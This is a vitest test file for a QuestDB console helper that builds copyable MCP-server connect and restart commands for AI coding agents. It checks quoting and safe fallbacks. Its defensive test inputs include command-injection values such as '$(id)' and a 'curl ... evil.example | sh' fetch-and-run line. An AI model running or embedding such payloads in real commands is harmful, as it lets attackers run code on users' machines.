import { describe, expect, it } from "vitest"
import { chatAgentFlagOf, chatAgentOf } from "../../utils/localAgent/chatAgents"
import { EXPECTED_MCP_VERSION } from "../../utils/mcp/protocolVersion"
import {
  connectCommandOf,
  consoleUrlOf,
  restartCommandOf,
} from "./connectCommand"

const ORIGIN = "https://console.example"
const NPX = `npx @questdb/mcp-server-questdb@${EXPECTED_MCP_VERSION}`

// The characters bash and zsh read specially in a word: the POSIX shell's
// blanks, operators, quotes, expansions and pattern characters, bash's
// history and brace expansion, and zsh's extended glob.
const SHELL_SPECIAL = new Set(" \t\n|&;<>()$`\\\"'*?[]#~=!{}^")

const commandAt = (pathname: string) =>
  connectCommandOf(consoleUrlOf({ origin: ORIGIN, pathname }), "npx")

describe("restarting the same agent", () => {
  const preset = { id: "codex", label: "Codex" } as const

  it.each(["/tmp/agent work", "C:\\Users\\My Account\\work"])(
    "preserves the workspace %s as one argument",
    (cwd) => {
      // Given an absolute workspace with spaces
      // When the console offers to reconnect the preset
      const command = restartCommandOf(ORIGIN, preset, cwd)

      // Then the path is a single literal argument
      expect(command).toBe(
        `${NPX} connect ${ORIGIN} --agent codex --workspace "${cwd}"`,
      )
    },
  )

  it.each([
    null,
    "",
    "relative",
    "/tmp/…",
    "/tmp/bad\nname",
    "/tmp/$name",
    '/tmp/"quoted"',
    "/tmp/%name%",
  ])("falls back to the original command for %j", (cwd) => {
    // Given a missing or unsupported workspace
    // When the console builds the restart guidance
    const command = restartCommandOf(ORIGIN, preset, cwd)

    // Then it must not offer a different workspace
    expect(command).toBeNull()
  })

  it("omits --workspace when the bridge used the default workspace, even for non-ASCII home paths", () => {
    // Given a preset agent running in the default workspace under a non-ASCII home path
    const nonAsciiDefault = "/Users/Emre Öztürk/.questdb/mcp-server/workspace"

    // When building npx and standalone restart commands
    const npxCommand = restartCommandOf(
      ORIGIN,
      preset,
      nonAsciiDefault,
      "npx",
      true,
    )
    const standaloneCommand = restartCommandOf(
      ORIGIN,
      preset,
      nonAsciiDefault,
      "standalone",
      true,
    )
    const customAgentCommand = restartCommandOf(
      ORIGIN,
      null,
      nonAsciiDefault,
      "npx",
      true,
    )

    // Then preset commands omit --workspace while custom agents still fall back
    expect(npxCommand).toBe(`${NPX} connect ${ORIGIN} --agent codex`)
    expect(standaloneCommand).toBe(
      `node mcp-server-questdb-${EXPECTED_MCP_VERSION}.mjs connect ${ORIGIN} --agent codex`,
    )
    expect(customAgentCommand).toBeNull()
  })
})

describe("the console address in the connect command", () => {
  it("uses the Antigravity executable name in the command users copy", () => {
    // Given a connected Antigravity agent
    const id = "antigravity"

    // When
    const command = connectCommandOf(ORIGIN, "npx", id)

    // Then
    expect(command).toBe(`${NPX} connect ${ORIGIN} --agent agy`)
  })

  it("maps native Grok Build to --agent grok and keeps --agent cursor for legacy Cursor CLI sessions", () => {
    // Given native grok, legacy cursor, label-only pairing links, and a custom agent
    const grok = chatAgentOf({ id: "grok", label: "Grok Build" })
    const legacy = chatAgentOf({ id: "cursor", label: "Grok Build" })
    const byGrokLabel = chatAgentOf({ label: "Grok Build" })
    const byLegacyLabel = chatAgentOf({ label: "Cursor" })
    const custom = chatAgentOf({ id: "custom-1234", label: "Grok Build" })

    // When building flags and restart commands
    const grokRestart = restartCommandOf(ORIGIN, grok, "/tmp/work")
    const legacyRestart = restartCommandOf(ORIGIN, legacy, "/tmp/work")

    // Then both resolve with Grok Build branding while preserving each runtime's restart flag
    expect(grok).toEqual({ id: "grok", label: "Grok Build" })
    expect(legacy).toEqual({ id: "cursor", label: "Grok Build" })
    expect(byGrokLabel).toEqual({ id: "grok", label: "Grok Build" })
    expect(byLegacyLabel).toEqual({ id: "grok", label: "Grok Build" })
    expect(custom).toBeNull()
    expect(chatAgentFlagOf("grok")).toBe("grok")
    expect(chatAgentFlagOf("cursor")).toBe("cursor")
    expect(grokRestart).toBe(
      `${NPX} connect ${ORIGIN} --agent grok --workspace "/tmp/work"`,
    )
    expect(legacyRestart).toBe(
      `${NPX} connect ${ORIGIN} --agent cursor --workspace "/tmp/work"`,
    )
  })

  it.each(["/c;id", "/$(id)", "/x;curl$IFS-sL$IFS'evil.example/a'|sh"])(
    "falls back to the origin for a crafted link %s",
    (path) => {
      // When
      const withAgent = connectCommandOf(
        consoleUrlOf({ origin: ORIGIN, pathname: path }),
        "standalone",
        "codex",
      )

      // Then
      expect(commandAt(path)).toBe(`${NPX} connect ${ORIGIN}`)
      expect(withAgent).toBe(
        `node mcp-server-questdb-${EXPECTED_MCP_VERSION}.mjs connect ${ORIGIN} --agent codex`,
      )
    },
  )

  it("keeps every ASCII character path free of shell specials and percent signs", () => {
    // Given
    const characters = Array.from({ length: 128 }, (_, code) =>
      String.fromCharCode(code),
    )

    for (const char of characters) {
      // When
      const words = commandAt(`/c${char}id`).split(" ")

      // Then the command is the launcher, `connect` and one printable word without `%`
      expect(words.slice(0, 3)).toEqual([...NPX.split(" "), "connect"])
      expect(words).toHaveLength(4)
      expect(words[3]).toMatch(/^[\x21-\x7e]+$/)
      expect(words[3]).not.toContain("%")
      expect([...words[3]].filter((c) => SHELL_SPECIAL.has(c))).toEqual([])
    }
  })

  it("keeps safe allowlisted subpaths and falls back to origin on percent or non-ASCII paths", () => {
    // Given safe and unsafe console pathnames
    // When building console URLs
    const atRoot = consoleUrlOf({
      origin: "http://localhost:9000",
      pathname: "/",
    })
    const underPath = consoleUrlOf({
      origin: ORIGIN,
      pathname: "/questdb-2_0/web.console/index.html",
    })
    const percentEncoded = consoleUrlOf({
      origin: ORIGIN,
      pathname: "/my%20console/",
    })
    const accented = consoleUrlOf({ origin: ORIGIN, pathname: "/café" })
    const emoji = consoleUrlOf({ origin: ORIGIN, pathname: "/a😀b" })

    // Then safe subpaths stay intact while percent and non-ASCII paths fall back to origin
    expect(atRoot).toBe("http://localhost:9000")
    expect(underPath).toBe(`${ORIGIN}/questdb-2_0/web.console`)
    expect(percentEncoded).toBe(ORIGIN)
    expect(accented).toBe(ORIGIN)
    expect(emoji).toBe(ORIGIN)
  })

  it.each([
    "/foo%CD%/bar",
    "/foo%DATE%/bar",
    "/foo%TEMP%/baz%20ok",
    "/a%2/b%",
    "/a%%20/c%2f",
  ])("never emits percent signs in copied commands for %s", (pathname) => {
    // Given a console pathname with percent sequences that cmd.exe could expand
    // When the console address is built
    const url = consoleUrlOf({ origin: ORIGIN, pathname })

    // Then it falls back to the origin with no percent signs
    expect(url).toBe(ORIGIN)
    expect(url).not.toContain("%")
  })

  it("quotes IPv6 literal origins in connect and restart commands", () => {
    // Given the console is served on an IPv6 literal origin
    const ipv6Origin = "http://[::1]:9000"
    const underPath = consoleUrlOf({ origin: ipv6Origin, pathname: "/sub" })

    // When building connect and restart commands
    const npxCommand = connectCommandOf(underPath, "npx", "codex")
    const standaloneCommand = connectCommandOf(ipv6Origin, "standalone")
    const restartCommand = restartCommandOf(
      ipv6Origin,
      { id: "codex", label: "Codex" },
      "/tmp/work",
    )

    // Then the URL argument is double-quoted so zsh does not glob brackets
    expect(npxCommand).toBe(`${NPX} connect "${ipv6Origin}/sub" --agent codex`)
    expect(standaloneCommand).toBe(
      `node mcp-server-questdb-${EXPECTED_MCP_VERSION}.mjs connect "${ipv6Origin}"`,
    )
    expect(restartCommand).toBe(
      `${NPX} connect "${ipv6Origin}" --agent codex --workspace "/tmp/work"`,
    )
  })
})
